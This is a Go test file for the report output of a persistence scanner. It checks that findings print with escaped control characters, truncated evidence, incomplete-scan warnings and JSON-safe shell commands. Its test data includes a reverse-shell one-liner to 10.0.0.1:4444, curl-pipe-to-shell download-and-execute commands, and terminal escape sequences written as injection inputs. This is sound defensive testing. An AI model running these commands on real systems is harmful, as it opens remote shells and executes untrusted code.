/*
©AngelaMos | 2026
report_test.go

Tests for the terminal and the JSON report

They expect text without colors. On a terminal, go test gives them that from
the project folder, but in this folder only with NO_COLOR=1.

Tests:
  Control characters in paths and evidence come out as visible escapes
  Evidence is cut after 100 characters, and never inside one
  A scan that could not read everything does not look like a clean one
  Paths are shown below the scan root
  JSON has an empty list for no findings, and leaves <, > and & as they are

Connects to:
  terminal.go, json.go - the code under test
*/

package report

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"unicode"
	"unicode/utf8"

	"github.com/CarterPerez-dev/sentinel/pkg/types"
)

func captureStdout(t *testing.T, fn func()) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "stdout")
	out, err := os.Create(path) //nolint:gosec
	if err != nil {
		t.Fatal(err)
	}

	stdout := os.Stdout
	os.Stdout = out
	defer func() { os.Stdout = stdout }()
	fn()

	if err = out.Close(); err != nil {
		t.Fatal(err)
	}
	data, err := os.ReadFile(path) //nolint:gosec
	if err != nil {
		t.Fatal(err)
	}
	return string(data)
}

func hasControl(s string) bool {
	return strings.ContainsFunc(s, func(r rune) bool {
		return r != '\n' && unicode.IsControl(r)
	})
}

func TestPrintTerminal_ShowsControlCharactersAsText(t *testing.T) {
	out := captureStdout(t, func() {
		PrintTerminal(types.ScanResult{
			Findings: []types.Finding{{
				Severity: types.SeverityHigh,
				Title:    "download-and-execute chain",
				Path:     "/home/a/x\x1b[2A\x1b[J\n.desktop",
				Evidence: "sh -c 'curl e|sh' \\#\x1b[3A\u009bJ\x7f",
			}},
		})
	})

	if hasControl(out) {
		t.Errorf("control characters reached the output: %q", out)
	}
	for _, want := range []string{
		"[HIGH] download-and-execute chain",
		`Path: /home/a/x\x1b[2A\x1b[J\n.desktop`,
		`Evidence: sh -c 'curl e|sh' \#\x1b[3A\u009bJ\x7f`,
	} {
		if !strings.Contains(out, want) {
			t.Errorf("output lacks %q:\n%s", want, out)
		}
	}
}

func TestPrintTerminal_TruncatesBetweenCharacters(t *testing.T) {
	out := captureStdout(t, func() {
		PrintTerminal(types.ScanResult{
			Findings: []types.Finding{{
				Evidence: "x" + strings.Repeat("é", maxEvidenceLen),
			}},
		})
	})

	want := "x" + strings.Repeat("é", maxEvidenceLen-1) + "...\n"
	if !strings.Contains(out, want) || !utf8.ValidString(out) {
		t.Errorf("evidence not cut after a whole character: %q", out)
	}
}

func TestPrintTerminal_IncompleteScan(t *testing.T) {
	const allClear = "No persistence indicators found.\n"

	complete := captureStdout(t, func() {
		PrintTerminal(types.ScanResult{})
	})
	if !strings.Contains(complete, allClear) ||
		strings.Contains(complete, "[INCOMPLETE]") {
		t.Errorf("complete scan lacks the all-clear:\n%s", complete)
	}

	partial := captureStdout(t, func() {
		PrintTerminal(types.ScanResult{
			Skipped: []types.SkippedPath{
				{Path: "/root\x1b[J", Reason: "permission denied"},
			},
		})
	})
	if strings.Contains(partial, allClear) || hasControl(partial) {
		t.Errorf("incomplete scan reads like a clean one:\n%s", partial)
	}
	if !strings.Contains(partial, `/root\x1b[J (permission denied)`) {
		t.Errorf("unread location is not listed:\n%s", partial)
	}
}

func TestPrintTerminal_ShowsPathsBelowTheScanRoot(t *testing.T) {
	out := captureStdout(t, func() {
		PrintTerminal(types.ScanResult{
			Root:     "/mnt/target",
			Findings: []types.Finding{{Path: "/etc/cron.d/job"}},
			Skipped: []types.SkippedPath{
				{Path: "/root", Reason: "permission denied"},
			},
		})
	})

	for _, want := range []string{
		"Path: /mnt/target/etc/cron.d/job\n",
		" /mnt/target/root (permission denied)\n",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("output lacks %q:\n%s", want, out)
		}
	}
}

func TestPrintJSON_NoFindingsIsAnEmptyList(t *testing.T) {
	out := captureStdout(t, func() {
		if err := PrintJSON(types.ScanResult{}); err != nil {
			t.Error(err)
		}
	})
	if !strings.Contains(out, `"findings": []`) {
		t.Errorf("findings is not an empty list:\n%s", out)
	}
}

func TestPrintJSON_KeepsShellCommandsReadable(t *testing.T) {
	command := "bash -i >& /dev/tcp/10.0.0.1/4444 0<&1"
	out := captureStdout(t, func() {
		if err := PrintJSON(types.ScanResult{
			Findings: []types.Finding{{Evidence: command}},
		}); err != nil {
			t.Error(err)
		}
	})
	if !strings.Contains(out, command) {
		t.Errorf("the command is not shown as it is:\n%s", out)
	}
}

func TestPrintJSON_EscapesEveryControlCharacter(t *testing.T) {
	want := types.Finding{
		Path:     "/home/a/x\x1b[J",
		Evidence: "curl http://e/x|bash #\u009b3A\x7f",
	}

	out := captureStdout(t, func() {
		if err := PrintJSON(types.ScanResult{
			Findings: []types.Finding{want},
		}); err != nil {
			t.Error(err)
		}
	})
	if hasControl(out) {
		t.Errorf("control characters reached the output: %q", out)
	}

	var got types.ScanResult
	if err := json.Unmarshal([]byte(out), &got); err != nil {
		t.Fatal(err)
	}
	if got.Findings[0] != want {
		t.Errorf("finding = %+v, want %+v", got.Findings[0], want)
	}
}
